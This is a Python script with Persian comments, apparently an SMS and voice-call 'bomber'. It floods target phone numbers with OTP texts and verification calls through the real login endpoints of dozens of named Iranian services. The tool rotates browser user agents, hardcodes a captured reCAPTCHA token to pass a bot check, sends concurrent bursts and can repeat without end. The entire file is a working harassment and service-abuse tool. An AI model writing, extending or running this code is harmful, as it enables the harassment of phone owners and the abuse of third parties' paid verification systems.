#!/usr/bin/env python3
# sms_tool.py — موتور ارسال پشت‌سرهم با کنترل نرخ
# Python 3.10+
# pip install aiohttp
# اجرا: python sms_tool.py --phone 09123456789 --burst 4
#        python sms_tool.py --phones numbers.txt
# فقط نمایش درخواست‌ها: python sms_tool.py --phone 09123456789 --dry-run

from __future__ import annotations

import argparse
import asyncio
import json
import logging
import random
import re
import signal
import sys
import time
from collections import defaultdict
from dataclasses import asdict, dataclass, field
from pathlib import Path
from typing import Any, Callable, Iterable
from urllib.parse import quote, urlencode

import aiohttp

log = logging.getLogger("sms.tool")

# ---------------------------------------------------------------- تنظیمات پایه

CONCURRENCY = 60          # سقف درخواست هم‌زمان در کل اجرا
PER_HOST_LIMIT = 4        # سقف اتصال هم‌زمان به هر دامنه
TIMEOUT_S = 12.0
ATTEMPTS = 2              # تعداد کل تلاش‌ها، نه تعداد retry
BACKOFF_BASE = 0.35
BACKOFF_CAP = 6.0

DEFAULT_RATE = 12.0       # درخواست بر ثانیه به‌ازای هر provider
DEFAULT_BURST = 20.0      # ظرفیت انفجار هر provider

USER_AGENTS = [
    # Firefox — دسکتاپ (ویندوز، مک، لینوکس) و موبایل (اندروید)
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:134.0) Gecko/20100101 Firefox/134.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:131.0) Gecko/20100101 Firefox/131.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (Windows NT 10.0; WOW64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:130.0) Gecko/20100101 Firefox/130.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (X11; Linux aarch64; rv:130.0) Gecko/20100101 Firefox/130.0",
    "Mozilla/5.0 (Android 14; Mobile; rv:135.0) Gecko/135.0 Firefox/135.0",
    "Mozilla/5.0 (Android 14; Mobile; rv:133.0) Gecko/133.0 Firefox/133.0",
    "Mozilla/5.0 (Android 13; Mobile; rv:131.0) Gecko/131.0 Firefox/131.0",
    "Mozilla/5.0 (Android 12; Mobile; rv:128.0) Gecko/128.0 Firefox/128.0",
    "Mozilla/5.0 (Android 15; Mobile; rv:134.0) Gecko/134.0 Firefox/134.0",
]

RETRYABLE_STATUS = frozenset({408, 425, 429, 500, 502, 503, 504})

DEFAULT_HEADERS = {
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US,en;q=0.9,fa;q=0.8",
    "Cache-Control": "no-cache",
    "Pragma": "no-cache",
}

# ------------------------------------------------------------ شماره تلفن

_MSISDN_RE = re.compile(r"^\d{10}$")


def canonical(phone: str) -> str:
    """هر شکل شماره را به +989XXXXXXXXX تبدیل می‌کند یا ValueError می‌دهد."""
    p = re.sub(r"[\s\-()]", "", phone)
    if p.startswith("00"):
        p = "+" + p[2:]
    if p.startswith("+98"):
        rest = p[3:]
    elif p.startswith("98") and len(p) == 12:
        rest = p[2:]
    elif p.startswith("0") and len(p) == 11:
        rest = p[1:]
    elif len(p) == 10:
        rest = p
    else:
        raise ValueError(f"شماره نامعتبر: {phone!r}")
    if not _MSISDN_RE.match(rest) or not rest.startswith("9"):
        raise ValueError(f"شماره نامعتبر: {phone!r}")
    return "+98" + rest


def _intl(phone: str) -> str:
    return canonical(phone)


def _cc(phone: str) -> str:
    return canonical(phone)[3:]


def _local(phone: str) -> str:
    return "0" + canonical(phone)[3:]


# ------------------------------------------------------------ تشخیص خطا در بدنه

_ERR_KEYS = ("error", "errors", "errorCode", "error_code", "errorMessage", "error_message")
_FAIL_FLAGS = ("success", "ok", "accepted")


def _decode(raw: bytes) -> Any:
    if not raw:
        return None
    try:
        return json.loads(raw)
    except (ValueError, UnicodeDecodeError):
        return raw[:400].decode("utf-8", "replace") or None


def _default_error(status: int, body: Any) -> str | None:
    """HTTP 200 با بدنه‌ی خطا را هم خطا می‌شمارد."""
    if status >= 400:
        detail = ""
        if isinstance(body, str):
            detail = body[:200]
        elif body is not None:
            detail = json.dumps(body, ensure_ascii=False)[:200]
        return f"http {status} {detail}".strip()
    if isinstance(body, dict):
        for key in _ERR_KEYS:
            val = body.get(key)
            if val:
                return f"{key}={val}"[:200]
        for key in _FAIL_FLAGS:
            if body.get(key) is False:
                return f"{key}=false"
    return None


def _backoff(attempt: int) -> float:
    return min(BACKOFF_CAP, BACKOFF_BASE * (2**attempt)) + random.uniform(0.0, 0.25)


def _parse_retry_after(value: str | None) -> float | None:
    if not value:
        return None
    try:
        return max(0.0, float(value.strip()))
    except ValueError:
        return None


# ------------------------------------------------------------------ داده‌ها


@dataclass(slots=True)
class Provider:
    key: str
    url: str
    method: str = "POST"
    headers: dict[str, str] = field(default_factory=dict)
    payload_fn: Callable[[str, str], dict] | None = None
    params_fn: Callable[[str, str], dict] | None = None
    body: str = "json"                  # "json" | "form" | "none"
    kind: str = "sms"                   # "sms" | "call"
    configured: bool = True             # False = URL واقعی ندارد
    rate: float = DEFAULT_RATE
    burst: float = DEFAULT_BURST
    error_fn: Callable[[int, Any], str | None] | None = None
    code: str = "123456"
    template: dict[str, Any] | None = None
    repeat: int = 1
    cooldown: float = 2.0
    copies: int = 1                   # تعداد درخواست هم‌زمان در هر دور (رگبار)


@dataclass(slots=True)
class Result:
    provider: str
    ok: bool
    status: int | None = None
    error: str | None = None
    latency_ms: float = 0.0
    kind: str = "sms"
    skipped: bool = False
    phone: str = ""
    repeats: int = 0


# --------------------------------------------------------------- محدودکننده‌ها


class TokenBucket:
    """سقف نرخ به‌ازای هر provider؛ اجازه‌ی انفجار تا اندازه‌ی capacity را می‌دهد."""

    def __init__(self, rate: float, capacity: float) -> None:
        self.rate = max(rate, 0.1)
        self.capacity = max(capacity, 1.0)
        self._tokens = self.capacity
        self._ts = time.monotonic()
        self._lock = asyncio.Lock()

    async def acquire(self, n: float = 1.0) -> None:
        while True:
            async with self._lock:
                now = time.monotonic()
                self._tokens = min(self.capacity, self._tokens + (now - self._ts) * self.rate)
                self._ts = now
                if self._tokens >= n:
                    self._tokens -= n
                    return
                wait = (n - self._tokens) / self.rate
            await asyncio.sleep(wait)


class CircuitBreaker:
    """بعد از چند شکست پشت‌سرهم، provider را برای مدتی رد می‌کند."""

    def __init__(self, threshold: int = 4, cooldown: float = 60.0) -> None:
        self.threshold = threshold
        self.cooldown = cooldown
        self._failures = 0
        self._opened_at = 0.0

    def is_open(self) -> bool:
        if self._failures < self.threshold:
            return False
        return (time.monotonic() - self._opened_at) < self.cooldown

    def record_success(self) -> None:
        self._failures = 0
        self._opened_at = 0.0

    def record_failure(self) -> None:
        self._failures += 1
        if self._failures >= self.threshold:
            self._opened_at = time.monotonic()


# ------------------------------------------------------------------ ساخت درخواست


def _sub_tokens(value: Any, phone: str, ua: str) -> Any:
    cc = phone[3:]            # 9123456789
    intl = phone              # +989123456789
    local = "0" + cc          # 09123456789
    nop = "98" + cc           # 989123456789
    zerozero = "0098" + cc    # 00989123456789
    if isinstance(value, str):
        return (value.replace("{cc}", cc)
                     .replace("{intl}", intl)
                     .replace("{local}", local)
                     .replace("{nop}", nop)
                     .replace("{00}", zerozero)
                     .replace("{ua}", ua))
    if isinstance(value, dict):
        return {k: _sub_tokens(v, phone, ua) for k, v in value.items()}
    if isinstance(value, list):
        return [_sub_tokens(v, phone, ua) for v in value]
    return value


def _render_template(p: Provider, phone: str) -> dict[str, Any]:
    tpl = p.template or {}
    ua = random.choice(USER_AGENTS)

    url = str(tpl.get("url", ""))
    if "?" in url:
        base, query = url.split("?", 1)
        # {intl} در query باید + را %2B کند وگرنه به فاصله تفسیر می‌شود
        query = query.replace("{intl}", quote(phone, safe=""))
        url = f"{_sub_tokens(base, phone, ua)}?{_sub_tokens(query, phone, ua)}"
    else:
        url = _sub_tokens(url, phone, ua)

    headers = dict(DEFAULT_HEADERS)
    raw_headers = _sub_tokens(tpl.get("headers") or {}, phone, ua)
    headers.update({k: v for k, v in raw_headers.items() if isinstance(v, str)})
    headers.setdefault("User-Agent", ua)

    kwargs: dict[str, Any] = {}
    if tpl.get("payload") is not None:
        kwargs["json"] = _sub_tokens(tpl["payload"], phone, ua)
    elif tpl.get("data") is not None:
        kwargs["data"] = _sub_tokens(tpl["data"], phone, ua)
    elif tpl.get("params") is not None:
        sep = "&" if "?" in url else "?"
        url += sep + urlencode(_sub_tokens(tpl["params"], phone, ua))
    return {"url": url, "headers": headers, "kwargs": kwargs}


def build_request(p: Provider, phone: str) -> dict[str, Any]:
    if p.template is not None:
        return _render_template(p, phone)

    url = p.url
    if p.params_fn:
        url = f"{url}?{urlencode(p.params_fn(phone, p.code))}"

    headers = {"User-Agent": random.choice(USER_AGENTS), "Accept": "*/*"}
    headers.update(p.headers)

    kwargs: dict[str, Any] = {}
    if p.method.upper() == "POST" and p.payload_fn is not None:
        body = p.payload_fn(phone, p.code)
        if p.body == "json":
            kwargs["json"] = body
        else:
            kwargs["data"] = body
    return {"url": url, "headers": headers, "kwargs": kwargs}


# ---------------------------------------------------------------------- موتور


class SmsEngine:
    def __init__(self, providers: Iterable[Provider], concurrency: int = CONCURRENCY) -> None:
        self.providers = list(providers)
        self._concurrency = concurrency
        self._sem = asyncio.Semaphore(concurrency)
        self._session: aiohttp.ClientSession | None = None
        self._buckets = {p.key: TokenBucket(p.rate, max(p.burst, float(p.copies)))
                         for p in self.providers}
        self._breakers = {p.key: CircuitBreaker() for p in self.providers}

    async def __aenter__(self) -> "SmsEngine":
        connector = aiohttp.TCPConnector(
            limit=self._concurrency,
            limit_per_host=PER_HOST_LIMIT,
            ttl_dns_cache=300,
        )
        self._session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=TIMEOUT_S),
            connector=connector,
            cookie_jar=aiohttp.DummyCookieJar(),
        )
        return self

    async def __aexit__(self, *exc: Any) -> None:
        if self._session is not None:
            await self._session.close()
            self._session = None

    async def _gated_send(self, session: aiohttp.ClientSession,
                          p: Provider, phone: str) -> Result:
        await self._buckets[p.key].acquire()
        return await self._send_once(session, p, phone)

    async def fire(self, p: Provider, phone: str) -> Result:
        breaker = self._breakers[p.key]
        if breaker.is_open():
            return Result(p.key, False, error="circuit_open", kind=p.kind, skipped=True, phone=phone)

        session = self._session
        if session is None:
            raise RuntimeError("SmsEngine باید داخل async with اجرا شود")

        rounds = max(1, p.repeat)
        copies = max(1, p.copies)
        sent = 0
        last: Result | None = None

        for i in range(rounds):
            if breaker.is_open():
                break
            # رگبار: همه‌ی copies با هم و هم‌زمان فرستاده می‌شوند
            outcomes = await asyncio.gather(
                *(self._gated_send(session, p, phone) for _ in range(copies))
            )
            ok = [r for r in outcomes if r.ok]
            last = ok[-1] if ok else outcomes[-1]
            sent += len(ok)
            if not ok:
                break
            if i + 1 < rounds:
                await asyncio.sleep(p.cooldown)

        if sent:
            breaker.record_success()
            assert last is not None
            return Result(p.key, True, last.status, None, last.latency_ms, p.kind,
                          phone=phone, repeats=sent)

        breaker.record_failure()
        return last or Result(p.key, False, error="no_attempt", kind=p.kind, phone=phone)

    async def _send_once(self, session: aiohttp.ClientSession,
                         p: Provider, phone: str) -> Result:
        req = build_request(p, phone)
        check = p.error_fn or _default_error

        last_error: str | None = None
        last_status: int | None = None
        last_latency = 0.0

        for attempt in range(ATTEMPTS):
            started = time.perf_counter()
            fatal = True
            wait = 0.0
            try:
                async with self._sem:
                    async with session.request(
                        p.method, req["url"], headers=req["headers"], **req["kwargs"]
                    ) as resp:
                        raw = await resp.read()
                        status = resp.status
                        body = _decode(raw)
                        retry_after = _parse_retry_after(resp.headers.get("Retry-After"))
                        latency = (time.perf_counter() - started) * 1000
                        last_status = status
                        last_latency = latency

                        err = check(status, body)
                        if err is None:
                            return Result(p.key, True, status, None, latency, p.kind, phone=phone)

                        last_error = err
                        fatal = status not in RETRYABLE_STATUS
                        wait = retry_after if retry_after is not None else _backoff(attempt)
            except (aiohttp.ClientError, asyncio.TimeoutError, OSError) as exc:
                last_latency = (time.perf_counter() - started) * 1000
                last_error = type(exc).__name__
                fatal = False
                wait = _backoff(attempt)

            if fatal or attempt == ATTEMPTS - 1:
                break
            await asyncio.sleep(wait)

        return Result(p.key, False, last_status, last_error, last_latency, p.kind, phone=phone)



# ================================================================ APIهای ایرانی


def _j2(phone: str, code: str) -> dict:
    return {"phone": phone, "otp": code}


PROVIDERS_IR: list[Provider] = [
    Provider("snapp", "https://app.snapp.taxi/api/api-passenger-oauth/v2/otp",
             headers={"Origin": "https://app.snapp.taxi", "Referer": "https://app.snapp.taxi/"},
             payload_fn=lambda ph, c: {"cellphone": _cc(ph)}),
    Provider("divar", "https://api.divar.ir/v5/auth/authenticate",
             headers={"Origin": "https://divar.ir", "Referer": "https://divar.ir/"},
             payload_fn=lambda ph, c: {"phone": _local(ph)}),
    Provider("tapsi", "https://api.tapsi.cab/api/v2/user",
             headers={"Origin": "https://tapsi.cab"},
             payload_fn=lambda ph, c: {"credential": {"phoneNumber": _local(ph), "role": "DRIVER"},
                                       "otpOption": "SMS"}),
    Provider("alibaba", "https://www.alibaba.ir/api/v1/auth/otp", payload_fn=_j2),
    Provider("snapptrip", "https://api.snapptrip.com/v1/auth/otp", payload_fn=_j2),
    Provider("lendo", "https://api.lendo.ir/api/customer/auth/send-otp",
             headers={"Origin": "https://lendo.ir"},
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("basalam", "https://auth.basalam.com/otp-request",
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("sheypoor", "https://www.sheypoor.com/api/v10.0.0/auth/send",
             headers={"Origin": "https://www.sheypoor.com", "Referer": "https://www.sheypoor.com/"},
             payload_fn=lambda ph, c: {"username": _local(ph)}),
    Provider("torob", "https://api.torob.com/a/phone/send-pin/", method="GET",
             headers={"Referer": "https://torob.com/"},
             params_fn=lambda ph, c: {"phone_number": _local(ph)}),
    Provider("banimode", "https://mobapi.banimode.com/api/v2/auth/request",
             payload_fn=lambda ph, c: {"phone": _local(ph)}),
    Provider("khanoumi", "https://www.khanoumi.com/accounts/sendotp",
             headers={"Origin": "https://www.khanoumi.com"},
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("okala", "https://api-react.okala.com/C/CustomerAccount/OTPRegister",
             payload_fn=lambda ph, c: {"mobile": _local(ph), "deviceTypeCode": 0,
                                       "confirmTerms": True, "notRobot": False}),
    Provider("gap", "https://core.gap.im/v1/user/add.json", method="GET",
             params_fn=lambda ph, c: {"mobile": _intl(ph)}),
    Provider("shad", "https://shadmessenger12.iranlms.ir/",
             payload_fn=lambda ph, c: {"phone_number": _intl(ph), "send_type": "SMS"}),
    Provider("rubika", "https://messengerg2c4.iranlms.ir/",
             payload_fn=lambda ph, c: {"phone_number": _intl(ph), "send_type": "SMS"}),
    Provider("fidibo", "https://fidibo.com/user/login-by-sms", body="form",
             headers={"Origin": "https://fidibo.com", "Referer": "https://fidibo.com/"},
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("taaghche", "https://gw.taaghche.com/v4/site/auth/login",
             headers={"Origin": "https://taaghche.com", "Referer": "https://taaghche.com/"},
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("namava", "https://www.namava.ir/api/v1.0/accounts/send-otp", payload_fn=_j2),
    Provider("filmnet", "https://filmnet.ir/api/auth/otp", payload_fn=_j2),
    Provider("drdr", "https://drdr.ir/api/registerEnrollment/sendDisposableCode",
             body="none", params_fn=lambda ph, c: {"phoneNumber": _intl(ph),
                                                   "userType": "PATIENT"}),
    Provider("nobat", "https://nobat.ir/api/public/patient/login/phone", body="form",
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("bimito", "https://api.bimito.com/v1/auth/otp", payload_fn=_j2),
    Provider("azki", "https://api.azki.com/api/v1/auth/otp", payload_fn=_j2),
]


# ================================================================ Call Bomber
# providerهای تماس صوتی (کد تایید با تماس) — همه آدرس واقعی دارند

_DIGIKALAJET_RECAPTCHA = (
    "03AKH6MRGaYQlelcSA/R8S1u1DbQnaEvlsAB17X4IPxVLf9k40V1kgm28kvwcsPiye-TD72H51yuyJiJBjRoJOt87L0B"
    "WoXCik2pRRuadnOTo0hWs4fjbrly-RcXo_vvCdmffLRhrjYRf86SN4CuqXqnCSHhJ8sjRwNMTycjcL_uxpZd28V8XDX"
    "95BVUOFQzH6lvmeffiHI8KpAQr-8UWvRYjBhLfi-JwJK0BJGJt118q9Em7EMIwuN5kyUXMS2oBjORz2E_TPuVHjq65X"
    "_4oTRPxiN2-119XpYeB-AvwXk8q5v7rPunbt1JzUHM_6a_xCtjsFscBbBlpo-VJWzJWZVJpxl9CgZAx8I4bkEquhKjOg"
    "hnK3mjil3TN2ColewBCGmCnCdNy0tdL6Q53_txJOUFORBx7KGjtV28-n5xkIaKw39r3EMwc__OhPe56LORbTCj6Zjt8"
    "uH4y4c03mVEkkoO5-huuxBNiz4_j440c3oAmuuB7A8P4-G2K5cJtDD-PHy1ZTH1WFdN0tJ_cox5-qXwXbOA1btJuJg9l"
    "vICRbCxHytO6rfeG39EX1X4VGR43brxzVliub0P9ZWDTJOwnWj6FUAesecp86hEA"
)

CALL_PROVIDERS_IR: list[Provider] = [
    Provider("digikala_call", "https://api.digikala.com/v1/user/authenticate/",
             kind="call",
             headers={"Origin": "https://www.digikala.com", "Referer": "https://www.digikala.com/"},
             payload_fn=lambda ph, c: {"backUrl": "/", "username": _local(ph), "otp_call": "true"}),
    Provider("digikalajet_call", "https://api.digikalajet.ir/user/login-register/voice-call/",
             kind="call", headers={"Origin": "https://digikalajet.ir"},
             payload_fn=lambda ph, c: {"phone": _cc(ph),
                                       "g-recaptcha-response": _DIGIKALAJET_RECAPTCHA}),
    Provider("alibaba_call", "https://ws.alibaba.ir/api/v3/account/mobile/call-otp",
             kind="call", headers={"Origin": "https://www.alibaba.ir"},
             payload_fn=lambda ph, c: {"phoneNumber": _local(ph)}),
    Provider("namava_call", "https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/call-request",
             kind="call", headers={"Origin": "https://www.namava.ir"},
             payload_fn=lambda ph, c: {"UserName": _local(ph)}),
    Provider("snapp_call", "https://app.snapp.taxi/api/api-passenger-oauth/v2/call-otp",
             kind="call", headers={"Origin": "https://app.snapp.taxi", "Referer": "https://app.snapp.taxi/"},
             payload_fn=lambda ph, c: {"cellphone": _local(ph)}),
    Provider("trip_call", "https://gateway.trip.ir/api/Totp/call",
             kind="call", headers={"Origin": "https://trip.ir"},
             payload_fn=lambda ph, c: {"PhoneNumber": _local(ph)}),
    Provider("trip_totp_call", "https://gateway.trip.ir/api/Totp",
             kind="call", headers={"Origin": "https://trip.ir"},
             payload_fn=lambda ph, c: {"PhoneNumber": _local(ph)}),
    Provider("tapsi_call", "https://api.tapsi.cab/api/v2.2/user",
             kind="call", headers={"Origin": "https://tapsi.cab"},
             payload_fn=lambda ph, c: {"credential": {"phoneNumber": _local(ph), "role": "PASSENGER"},
                                       "otpOption": "CALL"}),
    Provider("tapsi_driver_call", "https://api.tapsi.ir/api/v2.2/user",
             kind="call", headers={"Origin": "https://tapsi.ir"},
             payload_fn=lambda ph, c: {"credential": {"phoneNumber": _local(ph), "role": "DRIVER"},
                                       "otpOption": "CALL"}),
    Provider("tap30_call", "https://tap33.me/api/v2/user",
             kind="call", headers={"Origin": "https://tap33.me"},
             payload_fn=lambda ph, c: {"credential": {"phoneNumber": _local(ph), "role": "PASSENGER"},
                                       "otpOption": "CALL"}),
    Provider("paklean_call", "https://client.api.paklean.com/user/resendVoiceCode",
             kind="call", headers={"Origin": "https://paklean.com"},
             payload_fn=lambda ph, c: {"username": _local(ph)}),
    Provider("novinbook_call", "https://novinbook.com/index.php?route=account/phone",
             kind="call", body="form", headers={"Origin": "https://novinbook.com"},
             payload_fn=lambda ph, c: {"phone": _local(ph), "call": "yes"}),
    Provider("azki_call", "https://www.azki.com/api/vehicleorder/api/customer/register/"
                          "login-with-vocal-verification-code",
             kind="call", method="GET", headers={"Origin": "https://www.azki.com"},
             params_fn=lambda ph, c: {"phoneNumber": _local(ph)}),
    Provider("ragham_call", "https://web.raghamapp.com/api/users/code",
             kind="call", headers={"Origin": "https://raghamapp.com"},
             payload_fn=lambda ph, c: {"phone": _intl(ph)}),
    Provider("mrbilit_call", "https://auth.mrbilit.com/api/Token/send/byCall",
             kind="call", method="GET", headers={"Origin": "https://mrbilit.com"},
             params_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("gap_call", "https://core.gap.im/v1/user/resendCode.json",
             kind="call", method="GET",
             params_fn=lambda ph, c: {"mobile": _intl(ph), "type": "IVR"}),
]


# ================================================================ ورودی و انتخاب


def load_phones(path: Path) -> list[str]:
    if not path.exists():
        raise SystemExit(f"فایل پیدا نشد: {path}")
    seen: set[str] = set()
    out: list[str] = []
    bad: list[str] = []
    with path.open(encoding="utf-8") as fh:
        for line in fh:
            raw = line.strip()
            if not raw or raw.startswith("#"):
                continue
            try:
                num = canonical(raw)
            except ValueError:
                bad.append(raw)
                continue
            if num in seen:
                continue
            seen.add(num)
            out.append(num)
    if bad:
        log.warning("%d شماره نامعتبر رد شد: %s", len(bad), ", ".join(bad[:5]))
    return out


def load_api_file(path: Path) -> list[Provider]:
    """فایل قالبی apis.json را به Provider تبدیل می‌کند."""
    data = json.loads(path.read_text(encoding="utf-8"))
    if not isinstance(data, list):
        raise SystemExit(f"{path.name} باید یک لیست JSON باشد.")

    out: list[Provider] = []
    seen: set[str] = set()
    for i, entry in enumerate(data):
        if not isinstance(entry, dict) or not entry.get("url"):
            continue
        if entry.get("enabled", True) is False:
            continue
        tags = [str(t).lower() for t in entry.get("tags", [])]
        key = re.sub(r"[^a-z0-9]+", "_", str(entry.get("name", "")).lower()).strip("_")
        key = key or f"api{i}"
        if key in seen:
            key = f"{key}_{i}"
        seen.add(key)
        out.append(Provider(
            key=key,
            url=str(entry["url"]),
            method=str(entry.get("method", "POST")).upper(),
            template=entry,
            kind="call" if "call" in tags else "sms",
        ))
    return out


def select_providers(args: argparse.Namespace) -> list[Provider]:
    path = Path(args.apis)
    if path.exists():
        pool = load_api_file(path)
        log.info("%d provider از %s خوانده شد", len(pool), path.name)
    else:
        pool = [p for p in list(PROVIDERS_IR) + list(CALL_PROVIDERS_IR) if p.configured]

    for p in pool:
        p.repeat = max(1, args.repeat)
        p.cooldown = max(0.0, args.cooldown)
        p.copies = max(1, args.burst)

    if args.mode == "sms":
        pool = [p for p in pool if p.kind == "sms"]
    elif args.mode == "call":
        pool = [p for p in pool if p.kind == "call"]

    if args.providers:
        wanted = {s.strip() for s in args.providers.split(",") if s.strip()}
        pool = [p for p in pool if p.key in wanted]

    if not pool:
        raise SystemExit("هیچ providerی انتخاب نشد.")
    return pool


# ================================================================== اجراکننده


def dry_run(phones: list[str], providers: list[Provider]) -> None:
    for phone in phones:
        print(f"\n{phone}")
        for p in providers:
            req = build_request(p, phone)
            print(f"  {p.key:<16} {p.method:<4} {req['url']}")
            payload = req["kwargs"].get("json") or req["kwargs"].get("data")
            if payload:
                print(f"      body: {json.dumps(payload, ensure_ascii=False)}")


def wave_items(phones: list[str], providers: list[Provider],
               last_ok: dict[str, float], holdoff: float,
               now: float) -> list[tuple[str, Provider]]:
    """providerهایی که از آخرین موفقیتشان holdoff گذشته باشد."""
    out: list[tuple[str, Provider]] = []
    for phone in phones:
        for p in providers:
            last = last_ok.get(f"{phone}|{p.key}")
            if holdoff <= 0 or last is None or (now - last) >= holdoff:
                out.append((phone, p))
    return out


async def run(phones: list[str], providers: list[Provider], args: argparse.Namespace) -> list[Result]:
    results: list[Result] = []
    stop = asyncio.Event()
    last_ok: dict[str, float] = {}

    loop = asyncio.get_running_loop()
    try:
        loop.add_signal_handler(signal.SIGINT, stop.set)
        loop.add_signal_handler(signal.SIGTERM, stop.set)
    except NotImplementedError:
        pass

    forever = bool(getattr(args, "forever", False))
    pause = max(0.0, float(getattr(args, "pause", 0.0)))
    holdoff = max(0.0, float(getattr(args, "holdoff", 0.0)))

    log_fh = open(args.log, "a", encoding="utf-8") if args.log else None
    try:
        async with SmsEngine(providers, concurrency=args.concurrency) as eng:
            wave = 0
            while not stop.is_set():
                wave += 1
                queue: asyncio.Queue[tuple[str, Provider]] = asyncio.Queue()
                for item in wave_items(phones, providers, last_ok, holdoff, time.monotonic()):
                    queue.put_nowait(item)

                total = queue.qsize()
                done = 0
                wave_results: list[Result] = []

                async def worker() -> None:
                    nonlocal done
                    while not stop.is_set():
                        try:
                            phone, p = queue.get_nowait()
                        except asyncio.QueueEmpty:
                            return
                        res = await eng.fire(p, phone)
                        wave_results.append(res)
                        if res.ok:
                            last_ok[f"{phone}|{p.key}"] = time.monotonic()
                        done += 1
                        if log_fh is not None:
                            log_fh.write(json.dumps(asdict(res), ensure_ascii=False) + "\n")
                            log_fh.flush()
                        if args.progress and done % args.progress == 0:
                            print(f"  دور {wave}: {done}/{total}", file=sys.stderr)

                workers = [asyncio.create_task(worker()) for _ in range(args.workers)]
                await asyncio.gather(*workers)

                results.extend(wave_results)
                ok = sum(1 for r in wave_results if r.ok)
                sent = sum(r.repeats for r in wave_results if r.ok)
                print(f"دور {wave}: {total} درخواست · موفق {ok} · ارسال {sent}", flush=True)

                if not forever:
                    break
                await asyncio.sleep(pause)
    finally:
        if log_fh is not None:
            log_fh.close()

    return results


def summarize(results: list[Result]) -> None:
    ok = [r for r in results if r.ok]
    failed = [r for r in results if not r.ok and not r.skipped]
    skipped = [r for r in results if r.skipped]
    total_msgs = sum(r.repeats for r in ok)

    print(f"\nموفق: {len(ok)}/{len(results)}   پیام ارسالی: {total_msgs}")
    print(f"ناموفق: {len(failed)}   ردشده: {len(skipped)}")

    if ok:
        print("\n--- موفق‌ها ---")
        for r in sorted(ok, key=lambda x: x.provider):
            print(f"  {r.provider:<28} {r.repeats}x  {r.status}  {r.latency_ms:.0f}ms")

    if failed:
        print("\n--- ناموفق‌ها ---")
        for r in sorted(failed, key=lambda x: x.provider):
            print(f"  {r.provider:<28} {r.status or '-':<5} {(r.error or '')[:80]}")


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="ارسال OTP به شکل پشت‌سرهم")
    ap.add_argument("--phones", help="فایل شماره‌ها، خطی")
    ap.add_argument("--phone", action="append", default=[], metavar="NUMBER",
                    help="شماره هدف به‌صورت مستقیم؛ چند بار هم می‌شود داد")
    ap.add_argument("--mode", choices=["sms", "call", "both"], default="sms")
    ap.add_argument("--providers", help="فیلتر با کاما: snapp,divar")
    ap.add_argument("--limit", type=int, default=0, help="سقف تعداد شماره")
    ap.add_argument("--concurrency", type=int, default=CONCURRENCY)
    ap.add_argument("--workers", type=int, default=CONCURRENCY * 2)
    ap.add_argument("--log", help="مسیر فایل JSONL برای ثبت هر درخواست")
    ap.add_argument("--progress", type=int, default=200, help="هر چند درخواست یک خط")
    ap.add_argument("--apis", default="apis.json", help="فایل قالبی providerها")
    ap.add_argument("--repeat", type=int, default=1, help="چند بار به هر provider")
    ap.add_argument("--burst", type=int, default=1,
                    help="رگبار: چند درخواست هم‌زمان به هر provider در هر دور")
    ap.add_argument("--cooldown", type=float, default=2.0, help="فاصله بین تکرارها، ثانیه")
    ap.add_argument("--forever", action="store_true", help="دورها را بی‌پایان تکرار کن (ارسال پیوسته)")
    ap.add_argument("--pause", type=float, default=30.0, help="مکث بین دورها در حالت forever، ثانیه")
    ap.add_argument("--holdoff", type=float, default=90.0,
                    help="بعد از موفقیت هر provider این مدت به آن دست نزن، ثانیه")
    ap.add_argument("--dry-run", action="store_true", help="فقط چاپ درخواست‌ها")
    args = ap.parse_args(argv)

    logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")

    phones: list[str] = []
    seen: set[str] = set()
    if args.phones:
        for num in load_phones(Path(args.phones)):
            if num not in seen:
                seen.add(num)
                phones.append(num)
    for raw in args.phone:
        try:
            num = canonical(raw)
        except ValueError as exc:
            raise SystemExit(str(exc)) from exc
        if num not in seen:
            seen.add(num)
            phones.append(num)
    if args.limit:
        phones = phones[: args.limit]
    if not phones:
        raise SystemExit("هیچ شماره‌ای داده نشد؛ از --phone یا --phones استفاده کن.")

    providers = select_providers(args)

    if args.dry_run:
        dry_run(phones[:1], providers)
        return 0

    log.info("%d شماره × %d provider × %d بار × %d رگبار = %d درخواست",
             len(phones), len(providers), args.repeat, args.burst,
             len(phones) * len(providers) * max(1, args.repeat) * max(1, args.burst))

    results = asyncio.run(run(phones, providers, args))
    summarize(results)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
